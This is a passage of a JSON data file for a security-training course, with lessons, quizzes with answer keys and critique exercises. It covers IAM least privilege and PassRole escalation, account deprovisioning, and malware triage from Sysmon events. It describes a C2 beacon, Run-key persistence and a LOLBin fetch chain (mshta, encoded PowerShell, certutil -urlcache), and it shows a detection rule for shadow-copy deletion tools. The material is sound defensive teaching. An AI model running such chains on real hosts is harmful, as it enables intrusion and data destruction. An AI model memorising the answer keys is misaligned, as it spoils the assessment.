            "breaks": "Keycards are physically incapable of opening anything unprinted; IAM policies are LOGIC; an action like iam:PassRole is a keycard that can REPRINT other cards, which no hotel master key does. And 'expiry at checkout' is the part organizations actually fail at: in a hotel it is automatic, in a directory it requires the mover-leaver process and reviews this lesson is about."
          },
          "practice": {
            "worked": "Read the artifact policy as an escalation audit, actions first: GetObject/PutObject are the job; DeleteObject is excess (a compromised pipeline can ransom the artifacts); iam:CreateRole is suspicious; iam:PassRole is the primitive. Then resources: 'arn:aws:s3:::ci-artifacts/*' scopes the s3 actions properly, but the second Resource '*' applies to the whole statement, globalizing the iam actions. Narrate the single rewrite that fixes both dimensions at once.",
            "step2": "You must keep PassRole but defang it. State the two-line pattern that makes PassRole safe and why each line is necessary.",
            "step2sol": "Split PassRole into its own statement scoped by iam:PassedToService (or an explicit list of role ARNs), and remove iam:CreateRole entirely. PassRole limited to named roles grants only those roles' permissions; CreateRole is what turns PassRole into 'any power I can invent'; the pair together is the escalation.",
            "step3": "The PassRole scoping merges. Finish the review; verdict plus one sentence each: (a) s3:DeleteObject on ci-artifacts/*; (b) a deploy role with sts:AssumeRole on the account root principal; (c) the organization SCP allowing iam:* at account level.",
            "step3sol": "(a) Excess for a CI builder; artifacts are written, not pruned; move deletion to a lifecycle rule. (b) Over-broad: an unrestricted trust principal lets anything in the account assume the role; scope by condition keys (external-id, source) and named principals. (c) An SCP allowing iam:* caps nothing; SCPs are ceilings, and a ceiling at 'everything' makes every boundary below advisory.",
            "blank": "Blank slate: your org runs quarterly access reviews that 98% 'keep' everything. Write the review redesign; the evidence each reviewer sees, the default action, and the two metrics proving revocations actually happen; plus the one policy pattern you would ban org-wide and the escalation path it enables."
          },
          "critique": {
            "brief": "A teammate 'fixes' over-privilege with the change below. The auditor still flags the account. Find the conceptual flaw.",
            "code": "{\n  \"Effect\": \"Allow\",\n  \"Action\": [\"s3:*\", \"iam:PassRole\"],\n  \"Resource\": [\"arn:aws:s3:::ci-artifacts/*\"]\n}\n# reviewer note: \"removed the * resource; scope is clean now\"",
            "fix": "Two flaws survive the edit: s3:* on the bucket still includes DeleteBucket, PutBucketPolicy and versioning tampering; an ACTION wildcard defeats resource scoping because the extra powers were never about the ARN; and iam:PassRole remains UNSCOPED by any condition or role list, so the escalation primitive is fully intact. The broken assumption is that resource scope is the whole of least privilege. Fix: name the exact s3 actions the pipeline needs, and gate PassRole with iam:PassedToService or an explicit role ARN list."
          },
          "intro": "<p><strong>Least privilege</strong> means giving every user and service account only the exact permissions needed for its job, nothing more. <strong>RBAC</strong> (Role-Based Access Control) groups permissions into job roles so access stays consistent and easy to audit. Without regular access reviews, permissions pile up over time (privilege creep).</p>",
          "explain": "<div class=\"explain\"><h4>How RBAC and least privilege work together</h4><p>Instead of hand-picking permissions for 500 individuals, <strong>RBAC</strong> assigns permissions to roles (like <code>CI-Publisher</code> or <code>Billing-Viewer</code>) and assigns users to roles. When someone changes teams, you swap their role instead of leaving old permissions behind.</p><h4>Spotting over-broad cloud IAM policies</h4><p>In AWS/cloud IAM JSON policies, watch for three red flags:</p><ul><li><strong>Wildcard actions</strong> (<code>s3:*</code> or <code>*</code>): grants delete and policy-change powers when the job only needed upload (<code>s3:PutObject</code>).</li><li><strong>Wildcard resources</strong> (<code>\"Resource\": \"*\"</code>): applies to every bucket or role in the account instead of one specific ARN.</li><li><strong>Privilege-escalation actions</strong> (like <code>iam:PassRole</code> or <code>iam:CreateRole</code>): let a CI runner attach an admin role to a new compute instance and take over the account.</li></ul><h4>Common traps</h4><ul><li>Granting extra permissions 'just to make the build pass' and forgetting to tighten them later is the top source of cloud breaches.</li></ul></div>",
          "simple": {
            "title": "Least privilege",
            "svg": "<svg viewBox=\"0 0 720 140\" xmlns=\"http://www.w3.org/2000/svg\"><rect x=\"60\" y=\"35\" width=\"160\" height=\"70\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"140\" y=\"74\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">USER</text><line x1=\"220\" y1=\"70\" x2=\"280\" y2=\"70\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"280,70 270,65 270,75\" fill=\"hsl(217 32% 30%)\"/><rect x=\"280\" y=\"35\" width=\"160\" height=\"70\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"360\" y=\"74\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">ROLE</text><line x1=\"440\" y1=\"70\" x2=\"500\" y2=\"70\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"500,70 490,65 490,75\" fill=\"hsl(217 32% 30%)\"/><rect x=\"500\" y=\"35\" width=\"160\" height=\"70\" fill=\"none\" stroke=\"hsl(142 76% 36%)\"/><text x=\"580\" y=\"74\" text-anchor=\"middle\" fill=\"hsl(142 76% 36%)\" font-family=\"monospace\" font-size=\"14\">MIN GRANT</text></svg>"
          },
          "artifact": {
            "caption": "aws iam get-role-policy ci-deploy (excerpt)",
            "type": "policy",
            "body": "{\n  \"Version\": \"2012-10-17\",\n  \"Statement\": [{\n    \"Effect\": \"Allow\",\n    \"Action\": [\n      \"s3:GetObject\", \"s3:PutObject\",\n      <span class=\"err\">\"s3:DeleteObject\", \"iam:PassRole\", \"iam:CreateRole\"</span>\n    ],\n    \"Resource\": [\n      \"arn:aws:s3:::ci-artifacts/*\",\n      <span class=\"hl\">\"*\"</span>\n    ]\n  }]\n}",
            "notes": "<p><span class=\"an\">Read</span>A CI deploy role needs get/put on one bucket. It can instead <strong>delete objects anywhere</strong> and pass or create IAM roles; <code>iam:PassRole</code> with a wildcard resource is privilege escalation in one API call. The trailing <code>\"*\"</code> resource makes the s3 scoping decorative.</p>"
          },
          "recall": "Assign permissions by role (RBAC), scope actions and resources tightly, avoid wildcards and unnecessary iam:PassRole, and review access regularly.",
          "quiz": [
            {
              "q": "Which single removal from the artifact's policy most reduces privilege-escalation risk?",
              "o": [
                "s3:GetObject; read access leaks stored data",
                "iam:PassRole; attaching any role to a workload grants that role's full permissions",
                "s3:PutObject; although writes are the role's stated purpose",
                "The Version field; 2012-10-17 is a legacy dialect"
              ],
              "a": 1,
              "why": "PassRole lets the CI role adopt arbitrary IAM roles' permissions; a direct escalation primitive. GetObject/PutObject are the job.",
              "d": {
                "0": "GetObject is the role's job and its leak potential is bounded by bucket content; reading is not the ESCALATION primitive. Rank actions by what they can delegate, not by read-versus-write.",
                "2": "PutObject IS the stated purpose of a CI artifact role; removing it breaks the pipeline while removing no power that grants power. Purpose first, escalation second.",
                "3": "The Version field is required document syntax, not a legacy dialect; every AWS policy carries it. The finding must name a grant that grants power."
              }
            },
            {
              "q": "A quarterly review finds an engineer, transferred to engineering in December, still in finance-ro. What is this called and what closes it?",
              "o": [
                "Privilege creep; revoke the stale group membership after confirming the current role",
                "Separation of duties; require dual approval before the next login",
                "A permissions boundary; attach a managed policy to cap the account",
                "Break-glass access; document it as an emergency path"
              ],
              "a": 0,
              "why": "Rights that survive a role change are privilege creep; reviews exist precisely to revoke them. SoD and boundaries address different problems.",
              "d": {
                "1": "Separation of duties concerns splitting CONFLICTING POWERS (build, approve, deploy); not stale group membership after a transfer. The December transfer is the story; read for rights that outlived a role change.",
                "2": "A permissions boundary CAPS what an identity can ever do; it neither removes the stale grant nor addresses mover drift; the engineer simply stays over-privileged within the cap.",
                "3": "Break-glass is a deliberate, monitored emergency path; an unrevoked finance-ro membership is drift, not design, and documenting drift is how it becomes permanent."
              }
            },
            {
              "q": "Why does a 'read-only' role still deserve an access review?",
              "o": [
                "Reads cannot be logged by CloudTrail",
                "Read access to secrets stores, metadata services and backups is often enough to pivot or exfiltrate",
                "Read-only roles cannot be assumed through federation",
                "CloudWatch requires write access to record read events"
              ],
              "a": 1,
              "why": "Reading a secrets manager, snapshot or instance metadata is a lateral-movement jackpot; read is a scope, not a safety rating.",
              "d": {
                "0": "Reads are logged by CloudTrail precisely BECAUSE they matter; the logging is evidence of the risk's importance, not an argument against it. Re-read the option's premise.",
                "2": "Assumability is governed by trust policies and applies to roles of any read/write shape; read-only roles are routinely assumed, which is normal. The risk lives in what reading REACHES.",
                "3": "CloudWatch needing write access to receive events is unrelated to whether the REVIEWED role deserves scrutiny; the question is what read access to secrets stores and snapshots is worth to an attacker."
              }
            },
            {
              "q": "In l1 linux you read a sudoers line: 'deploy ALL=(ALL) NOPASSWD: /usr/bin/systemctl restart myapp'; an allowlist of exactly one command, praised precisely because it could not be broadened. The artifact's IAM policy is the same idea with a sharper failure mode. Which IAM construct is the direct analogue of a too-broad sudoers line, and why is the cloud analogue WORSE?",
              "o": [
                "Resource wildcards ('*'); worse because cloud APIs have no sudo -l to list effective grants",
                "Action wildcards over power actions ('iam:*', 's3:*'); worse because cloud actions can CREATE and DELEGATE new authority (PassRole, AttachRolePolicy), which a sudoers command can never do to arbitrary other principals",
                "The Version field; worse because 2012-10-17 is a legacy dialect",
                "Condition keys; worse because they are only evaluated at runtime"
              ],
              "a": 1,
              "why": "The sudoers analogue of breadth is the command list, and in cloud the command list can self-amplify: iam:* lets the holder mint and attach privilege that outlives and exceeds the original grant; delegation that delegates. Resource wildcards widen blast radius but never add power; action wildcards over delegation primitives do.",
              "d": {
                "0": "Resource wildcards are real breadth but scope WHERE, not WHAT; 's3:GetObject on *' can never grant more than reading. The sudoers line's danger lives in WHICH COMMANDS, and cloud command lists can mint new authority.",
                "2": "The Version field is mandatory document syntax shared by every AWS policy; it grants nothing, and changing it is not an audit finding. Do not mistake dialect for scope.",
                "3": "Condition keys NARROW grants; that is their entire purpose, and an unconditioned grant is the risk the conditions would fix. The option names the cure as the disease."
              }
            }
          ]
        },
        {
          "id": "lifecycle",
          "title": "Account lifecycle & provisioning",
          "mins": 11,
          "puzzle": {
            "q": "The artifact shows j.turner: terminated 11/02, accountStatus still active, lastLogin 11/30. HR insists 'we disabled him in the HR system the same day'; and HR's records confirm it. Both systems are telling the truth, and the gap between them IS the finding. Where did the disablement stop, and what artifact proves the missing step?",
            "hint": "The HR record and the directory record are different systems joined by a sync; ask what the sync logged on 11/02.",
            "answer": "HR disabled the employee record; the identity sync that should propagate 'terminated' into the directory (a SCIM event, connector run or provisioning job) either failed silently or never processed the record, leaving the directory account active. The proof artifact is the sync/provisioning log for 11/02: an error, a skipped record, or the absence of any event. This is exactly why sync-failure alerting; not merely sync existence; is the control."
          },
          "analogy": {
            "model": "Account lifecycle is a hotel's guest records: check-in creates the key, room changes update it, check-out kills it the same day; and housekeeping only services rooms the front desk marked vacant.",
            "breaks": "A hotel's front desk and door locks are one system with instant propagation; corporate HR and the directory are separate systems joined by a sync that lags or fails silently; the room stays 'occupied' for weeks after the guest leaves. And nobody checks into a hotel by impersonating a departed guest; a valid-looking directory account is exactly that heist, which is why the join must be monitored, not assumed."
          },
          "practice": {
            "worked": "Audit the artifact pair: j.turner is the leaver failure; active status plus a post-termination login is the orphan signature; k.reyes is the mover failure; finance-ro surviving an engineering transfer. For each, narrate the chain that should have acted (HR event, then sync, then directory write) and the specific log line that would distinguish 'acted and failed' from 'never ran'.",
            "step2": "You may implement ONE automation that shrinks orphan risk most, with one constraint: it must also detect its own failure. What do you build?",
            "step2sol": "Event-driven deprovisioning: the HR termination webhook triggers a same-day SCIM/directory disable, AND a heartbeat/last-event monitor alerts when the sync itself goes quiet or reports errors; the failure-detection half is what makes the automation trustworthy, because a silently stopped sync looks exactly like a quiet HR department.",
            "step3": "Deprovisioning automation is live. Finish the coverage: for (a) service accounts, (b) break-glass administrators, (c) API keys and OAuth grants; state the lifecycle control each needs and why the joiner/mover/leaver flow does not cover it by default.",
            "step3sol": "(a) Service accounts: a named owner, quarterly review, credential rotation schedule; they have no HR record, so no termination event ever fires for them. (b) Break-glass: enabled, monitored, rotated after every use, test login at least annually; their lifecycle is eventful by design and needs its own loop. (c) Keys and grants outlive the account status flag (the disable-versus-delete trap): sweep and revoke them in the same termination event, or 'disabled' accounts keep working via existing credentials.",
            "blank": "Blank slate: an audit finds 40 active accounts of terminated employees across three systems with no sync between them. Write the remediation project plan; evidence gathering, the canonical-source decision, the sync architecture, and exit criteria with metrics; that gets time-to-disable under one day and keeps it there through the next reorganization."
          },
          "critique": {
            "brief": "A teammate automates leaver processing as below. It runs green every night and the dashboard shows zero errors. Find the conceptual flaw.",
            "code": "# nightly leaver sync (cron 02:00)\nSELECT employee_id FROM hr.employees\n WHERE status = 'terminated'\n   AND term_date &gt;= CURRENT_DATE - 7\n\nfor each: ldapmodify -c 'status: disabled'\n# log: \"0 errors, 12 accounts processed\"",
            "fix": "The flaw is the 7-day batch window plus status-only disablement: leavers spend up to a week as fully active accounts (the lesson's batch-delay gap), and only the LDAP status flips; group memberships, active sessions, tokens and API keys all survive, so 'disabled' accounts keep working through existing credentials. The broken assumption is that a nightly field-write equals deprovisioning. Fix: trigger on the HR termination EVENT for same-day action, sweep memberships/tokens/keys in the same job, and alert when the input stream itself goes quiet."
          },
          "intro": "<p><strong>Account lifecycle management</strong> covers the full journey of an identity: Joiner (onboarding), Mover (changing roles), and Leaver (offboarding). Orphaned accounts left active after someone quits or switches teams are a favorite target for attackers because nobody watches them.</p>",
          "explain": "<div class=\"explain\"><h4>The Joiner-Mover-Leaver (JML) loop</h4><ul><li><strong>Joiner</strong>: HR creates a record in the source of truth, which automatically provisions the right baseline accounts and roles (often via SCIM).</li><li><strong>Mover</strong>: when someone switches departments, remove their OLD team's permissions as you add the new ones to prevent privilege creep.</li><li><strong>Leaver</strong>: the moment HR marks someone terminated, disable the account, revoke all active SSO sessions/tokens, and disable API keys or SSH keys.</li></ul><h4>Why offboarding fails in practice</h4><p>Disabling a user in HR or Active Directory does not automatically log them out of active cloud sessions or disable local app accounts that are not tied to SSO. Also, nightly sync scripts that filter by <code>termination_date = TODAY</code> miss anyone whose termination was backdated or failed during a brief outage.</p><h4>Common traps</h4><ul><li>Reconcile the full active list against HR regularly rather than only checking 'terminated today'.</li><li>Always revoke active tokens and refresh cookies during offboarding, not just the password.</li></ul></div>",
          "simple": {
            "title": "Hire to exit",
            "svg": "<svg viewBox=\"0 0 720 140\" xmlns=\"http://www.w3.org/2000/svg\"><rect x=\"60\" y=\"35\" width=\"160\" height=\"70\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"140\" y=\"74\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">JOINER</text><line x1=\"220\" y1=\"70\" x2=\"280\" y2=\"70\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"280,70 270,65 270,75\" fill=\"hsl(217 32% 30%)\"/><rect x=\"280\" y=\"35\" width=\"160\" height=\"70\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"360\" y=\"74\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">MOVER</text><line x1=\"440\" y1=\"70\" x2=\"500\" y2=\"70\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"500,70 490,65 490,75\" fill=\"hsl(217 32% 30%)\"/><rect x=\"500\" y=\"35\" width=\"160\" height=\"70\" fill=\"none\" stroke=\"hsl(142 76% 36%)\"/><text x=\"580\" y=\"74\" text-anchor=\"middle\" fill=\"hsl(142 76% 36%)\" font-family=\"monospace\" font-size=\"14\">LEAVER</text></svg>"
          },
          "artifact": {
            "caption": "ldapsearch ou=people (excerpt)",
            "type": "table",
            "body": "dn: uid=j.turner,ou=people,dc=corp,dc=io\nuid: j.turner\n<span class=\"err\">accountStatus: active</span>\nlastLogin: 2026-11-30T22:14Z   <span class=\"cm\"># terminated 2026-11-02</span>\n\n<span class=\"hl\">dn: uid=k.reyes,ou=people,dc=corp,dc=io\nuid: k.reyes\naccountStatus: active\nlastLogin: 2026-12-23T09:02Z\nmemberOf: cn=finance-ro,ou=groups,dc=corp,dc=io   # moved to engineering 12/01</span>",
            "notes": "<p><span class=\"an\">Read</span>Two lifecycle failures in four entries: j.turner is a <strong>leaver never deprovisioned</strong>; still active four weeks after termination; k.reyes is a <strong>mover</strong> whose old finance-ro membership was never reconciled.</p>"
          },
          "diagram": {
            "title": "Joiner, mover, leaver; where access drifts",
            "svg": "<svg viewBox=\"0 0 720 180\" xmlns=\"http://www.w3.org/2000/svg\"><rect x=\"40\" y=\"70\" width=\"170\" height=\"50\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"125\" y=\"92\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"12\">Joiner</text><text x=\"125\" y=\"110\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"11\">birthright roles</text><line x1=\"210\" y1=\"95\" x2=\"280\" y2=\"95\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"280,95 270,90 270,100\" fill=\"hsl(217 32% 30%)\"/><rect x=\"280\" y=\"70\" width=\"170\" height=\"50\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"365\" y=\"92\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"12\">Mover</text><text x=\"365\" y=\"110\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"11\">reconcile old + new</text><line x1=\"450\" y1=\"95\" x2=\"520\" y2=\"95\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"520,95 510,90 510,100\" fill=\"hsl(217 32% 30%)\"/><rect x=\"520\" y=\"70\" width=\"170\" height=\"50\" fill=\"none\" stroke=\"hsl(142 76% 36%)\"/><text x=\"605\" y=\"92\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"12\">Leaver</text><text x=\"605\" y=\"110\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"11\">disable + revoke same day</text></svg>"
          },
          "recall": "Drive accounts from one HR source of truth, revoke sessions and keys immediately on termination, and strip old access when people change roles.",
          "quiz": [
            {
              "q": "Which attribute pair in the artifact proves j.turner's account is orphaned?",
              "o": [
                "uid together with accountStatus",
                "lastLogin of 2026-11-30 against a 2026-11-02 termination, with accountStatus still active",
                "The absence of memberOf; leavers must hold no groups",
                "The dn path ou=people, which implies current employment"
              ],
              "a": 1,
              "why": "Active status plus post-termination activity is the orphan signature; group membership and dn say nothing about employment.",
              "d": {
                "0": "uid plus accountStatus describes the account object; every active account in the directory has both. Proving ORPHANING requires the termination fact, which lives in the HR system, joined to this state.",
                "2": "An empty memberOf is unusual but proves nothing about employment; contractors and machine roles legitimately hold no groups. The pair must join directory state to an HR fact.",
                "3": "DN paths are addressing, not evidence; ou=people holds every account ever created, including the long-departed. Syntax never proves a lifecycle event."
              }
            },
            {
              "q": "HR feeds the IdP by weekly CSV, so leavers keep access up to six days. Which change most directly shrinks that window?",
              "o": [
                "Run the same CSV import nightly instead of weekly",
                "Event-driven sync on HR termination events with a same-day SLA and an alert on sync failure",
                "Disable all accounts every Friday at close of business",
                "Require managers to file deprovisioning tickets within 24 hours"
              ],
              "a": 1,
              "why": "Only event-driven deprovisioning removes the batch delay; nightly CSVs shrink but preserve it, and ticket-based flows depend on memory.",
              "d": {
                "0": "A nightly CSV shrinks the window to about a day but preserves the batch architecture; leavers still wait for the next import, and the job still fails silently. The question asks for the structural fix, not a faster batch.",
                "2": "Bulk Friday disables create availability incidents and still leave multi-day windows midweek; the batch approach with a worse blast radius. Event-driven same-day sync is the structural answer.",
                "3": "Manager tickets reintroduce the memory dependency the lesson names as where gaps hide; the SLA lands on a human instead of on the event. Automation with failure alerting is the control."
              }
            },
            {
              "q": "What keeps break-glass administrator accounts from becoming the weakest link?",
              "o": [
                "A single shared password stored in the team vault",
                "No MFA, so responders can always log in during an outage",
                "Monitoring, credential rotation on every use, alerting, and a test login at least annually",
                "Disabled by default and enabled after ticket approval"
              ],
              "a": 2,
              "why": "The control set is monitoring plus rotation-on-use plus periodic testing; a disabled or unmonitored break-glass account is either an outage risk or a silent backdoor.",
              "d": {
                "0": "One shared password in a vault is a single point of compromise with zero attribution; exactly what break-glass accounts must avoid. The control set concerns monitoring and rotation, not storage elegance.",
                "1": "No-MFA break-glass is a deliberate trade ONLY when compensating monitoring and alerting exist; offered alone, it makes the account the domain's weakest link. The option is missing its other half.",
                "3": "Disabled-by-default with ticket-based enablement is the OPPOSITE of break-glass: outages are precisely when the ticket queue is unavailable. Availability of the emergency path is a design requirement."
              }
            },
            {
              "q": "In l1 linux you saw that deleting a user does not clean the estate: an attacker (or a forgotten admin) may have left a public key in a shared account's authorized_keys, or a cron entry running under the departed user's name; artifacts that outlive the account object. Give the IAM-lifecycle translation of that lesson.",
              "o": [
                "Deleting the directory account removes all access, so no translation is needed",
                "Account status is one artifact among many: termination must sweep the credentials that outlive the flag; API keys, OAuth grants, SSH keys on service accounts, scheduled automations, mailbox forwarding; because each is an authorized_keys equivalent",
                "The translation is to never delete accounts, only disable them",
                "The translation is to rotate shared-account passwords monthly"
              ],
              "a": 1,
              "why": "The l1 lesson's point was that access persists in artifacts beyond the account object; identity estates have the same class; tokens, keys, grants and automations; and the termination event must address each explicitly. The artifact's own note ('verify group memberships, tokens and API keys, which outlive the account status flag') is this exact translation.",
              "d": {
                "0": "The directory account is one object; service accounts, tokens and keys are separate principals and secrets that were never 'the account'. The l1 cron/authorized_keys observation is precisely this gap wearing different clothes.",
                "2": "Disable-not-delete is a sound RETENTION posture, but it does not perform the artifact sweep; disabled accounts with live keys are the quietest backdoors. Retention and revocation are different controls answering different questions.",
                "3": "Monthly rotation shrinks a window that should not exist at all, and it does nothing for OAuth grants or scheduled automations. The lesson is a termination-time inventory sweep, not a rotation cadence."
              }
            }
          ]
        }
      ],
      "challenge": [
        {
          "q": "An auditor samples a service account: password never rotated, no MFA, interactive logon rights on 12 servers. Highest-leverage change?",
          "o": [
            "Rotate the password to 40 characters on a quarterly schedule",
            "Convert to a workload identity (key or certificate) with scoped rights and no interactive logon",
            "Add the account to a privileged-access monitoring group",
            "Rename it so credential-spray lists miss it"
          ],
          "a": 1,
          "why": "Workload identities remove the password and the interactive surface entirely; rotation and monitoring manage the risk you could have deleted.",
          "d": {
            "0": "A 40-character quarterly password is still a password: interactive logon rights and static-secret risk remain, and quarterly rotation is a calendar, not a control. Delete the CLASS of risk, not its value.",
            "2": "Monitoring a service account watches a risk you could have deleted; reasonable for privileged HUMANS whose identities must persist; workloads should not need watching for credential misuse that better design removes.",
            "3": "Renaming dodges spray lists only until the new name leaks, and it does nothing about interactive rights or rotation debt. A rename is cosmetic against a structural finding."
          }
        },
        {
          "q": "Your billing API accepts any token whose signature verifies, regardless of aud. Given the artifact claim set, what is the exploit?",
          "ctx": "{\"iss\":\"https://idp.corp.io\",\"aud\":\"billing-api\",\"groups\":[\"finance-admin\"]}",
          "o": [
            "Signature forgery through algorithm confusion",
            "A token minted for a different client; valid signature, wrong audience; is accepted, carrying its claims into your service",
            "Replay of expired tokens after clock drift",
            "A downgrade from RS256 to HS256 mid-session"
          ],
          "a": 1,
          "why": "Audience validation is what stops cross-client token reuse; a validly signed token for another service is still a foreign token.",
          "d": {
            "0": "Algorithm confusion is a signature-FORGERY class; the artifact scenario accepts honestly signed tokens, so forging is unnecessary. Read the claim set: the exploit is acceptance policy, not cryptography.",
            "2": "Clock drift is a minor expiry edge case; the exploit here works with perfectly FRESH tokens; replay-after-expiry is a different bug that exp validation already covers.",
            "3": "Mid-session algorithm downgrades belong to the confusion class again; but the artifact's flaw accepts ANY valid signature regardless of aud, so no downgrade is needed for the cross-client replay to succeed."
          }
        },
        {
          "q": "An access review shows 60% of engineers in both dev-ro and dev-rw groups. Root cause and fix?",
          "o": [
            "Duplicate groups; delete dev-ro entirely",
            "Role-design flaw: overlapping grants without separation; redesign so write implies read, then reconcile memberships",
            "Engineers genuinely need both; document the exception",
            "Migrate every resource to attribute-based access control"
          ],
          "a": 1,
          "why": "Overlapping roles breed creep; fix the model (write implies read) and reconcile. Exceptions and re-platforming defer the problem.",
          "d": {
            "0": "Deleting dev-ro 'fixes' the symptom by breaking legitimate readers; the redesign where write implies read keeps the model clean AND the groups simple. Deletion is not redesign.",
            "2": "Documenting an exception ratifies the overlap and guarantees its return; exceptions are for rare, reviewed cases, and 60% is not rare. Fix the model.",
            "3": "An ABAC migration is a platform project that leaves today's overlap intact for months; and ABAC without redesigned roles expresses the same over-grants as attributes. Model first, platform later."
          }
        },
        {
          "q": "Push-fatigue attacks defeat your number-less MFA for administrators. Which factor do you standardize on?",
          "o": [
            "TOTP with a 15-second refresh window",
            "FIDO2 security keys or platform passkeys, with number matching where push remains in use",
            "SMS codes to the registered phone number",
            "One-time codes delivered by email"
          ],
          "a": 1,
          "why": "Origin-bound, unphishable factors end fatigue attacks outright; number matching is the fallback where push must stay.",
          "d": {
            "0": "A 15-second TOTP window barely narrows the relay window; an AiTM proxy forwards codes within seconds of display. TOTP remains relayable by design; only origin binding ends the class.",
            "2": "SMS is the most relayable and hijackable factor on the list; standardizing on it after a demonstrated relay attack inverts the lesson's ladder.",
            "3": "Email codes add a third phishable channel that inherits the mailbox's own compromise state; a downgrade dressed as a factor."
          }
        },
        {
          "q": "Post-incident review of a phishing compromise: the user had SMS MFA and the attacker relayed the code in real time. Which control would have stopped this class of attack?",
          "o": [
            "A 10-minute TOTP refresh interval",
            "FIDO2/WebAuthn; the ceremony is bound to the legitimate origin, so a lookalike site cannot relay it",
            "Longer SMS codes with a 60-second expiry",
            "Conditional access requiring a corporate IP range"
          ],
          "a": 1,
          "why": "Origin binding is the property SMS and TOTP lack; relay attacks die at FIDO2. IP conditions help but are trivially satisfied by VPN pivots.",
          "d": {
            "0": "A 10-minute TOTP window is irrelevant to a live relay; the proxy forwards the current code instantly regardless of its validity period. Window length never touched relayability.",
            "2": "Longer SMS codes with faster expiry are still one-time codes over a hijackable, relayable channel; every property the attack used remains intact. Same mechanism, adjusted numbers.",
            "3": "Corporate-IP conditional access helps, as the option's own VPN-pivot concession admits; attackers satisfy IP conditions trivially. Stronger than nothing, not sufficient against relay."
          }
        }
      ]
    },
    {
      "id": "threats",
      "title": "Threats, Malware & Social Engineering",
      "code": "THR",
      "skill": "Classify live malware, phishing and availability events from logs and headers, and pick the response that actually changes the outcome.",
      "blurb": "Malware classes, phishing mechanics, extortion economics and availability attacks.",
      "tags": "malware trojan worm rat ransomware lolbin sysmon phishing bec spf dkim dmarc ddos syn flood amplification dos",
      "subs": [
        {
          "id": "malware",
          "title": "Malware taxonomy",
          "mins": 11,
          "puzzle": {
            "q": "The artifact's Sysmon chain ends at a Run-key persistence entry for svchost32.exe. The responder kills the process and deletes the binary; EDR declares the host clean. Ninety minutes later the file is back at the same path. There was no user at the keyboard, and no network fetch appears anywhere in the intervening Sysmon log. What recreated it, and why does that rule out the usual suspects?",
            "hint": "Persistence means the SYSTEM recreates the payload; read the Run key's semantics backwards.",
            "answer": "The Run key did: at the next logon, Windows launches every HKCU Run value, and the responder removed the process and binary but left the registration; so Windows itself re-executed the payload (from a surviving copy or the still-present dropper staging) with no network and no human needed. No attacker action was required at all, which is precisely why the lesson says remove the MECHANISM, not just the binary, and verify with a reboot before calling a host clean."
          },
          "analogy": {
            "model": "Malware taxonomy is animal tracking: you identify the species by BEHAVIOR; what it eats, how it moves, whether it travels in herds; not by whichever footprint it happened to leave this morning.",
            "breaks": "Animal species are fixed; modern intrusions are chimeras; a trojan on day one, worm-like spread by day three, a RAT the whole time; so classification is per-behavior-per-moment, never a label that sticks. And tracks can be faked: living-off-the-land means the animal wears another animal's prints, which is why process LINEAGE beats name matching in every triage."
          },
          "practice": {
            "worked": "Classify the artifact event by event: EventID 1; parent invoice_scan.pdf.exe spawning svchost32.exe from AppData; is a user-executed trojan dropper impersonating a system name in a user-writable path. EventID 3; periodic beacon to 185.220.101.44:443; is C2 egress; note the regularity. EventID 13; HKCU Run value OneDriveSync pointing at the payload; is persistence masquerading as a sync tool. Narrate which single event, left unremediated, resurrects the other two.",
            "step2": "You must evict this host in the next maintenance window. State the minimal correct remediation set; the smallest list of actions after which a reboot provably leaves the host clean; and why each item earns its place.",
            "step2sol": "Delete the Run value AND the binary; sweep the other persistence locations (scheduled tasks, services, WMI subscriptions, startup folder) for references to the same path; reboot; verify via Sysmon that no event references the removed path. Each sweep exists because any surviving reference re-executes, and the reboot is the only test that proves the set was complete.",
            "step3": "The host is clean. Finish the hunt: mail gateway logs show the same attachment delivered to 200 hosts. For (a) detection, (b) prevention, (c) finding patient zero; state what artifact you build and what it must contain.",
            "step3sol": "(a) A correlation rule on the chain signature; user-writable path, system-name lookalike, Run-key write; firing at stage 1 rather than at the beacon. (b) Attachment handling policy: block double-extension executables from executing in user-writable directories, plus user coaching using this exact artifact. (c) Patient zero: mail delivery logs joined to first-execution Sysmon timestamps; the earliest 4688 whose parent image is the attachment.",
            "blank": "Blank slate: EDR shows a LOLBin chain (mshta, then powershell -enc, then certutil -urlcache) on a finance host, persistence not yet found. Write the investigation runbook; evidence captured in order of volatility, the pivots you run from the decoded command, and the go/no-go criteria for reimaging; that preserves the chain story for the RCA."
          },
          "critique": {
            "brief": "A teammate writes this 'ransomware-prep' detection for the SIEM. It looks reasonable in the review doc. Find the conceptual flaw.",
            "code": "# detection: ransomware preparation phase\nif process_name in [\"vssadmin.exe\", \"wbadmin.exe\"]:\n    alert(severity=1, msg=\"shadow copy deletion - ransomware prep\")",
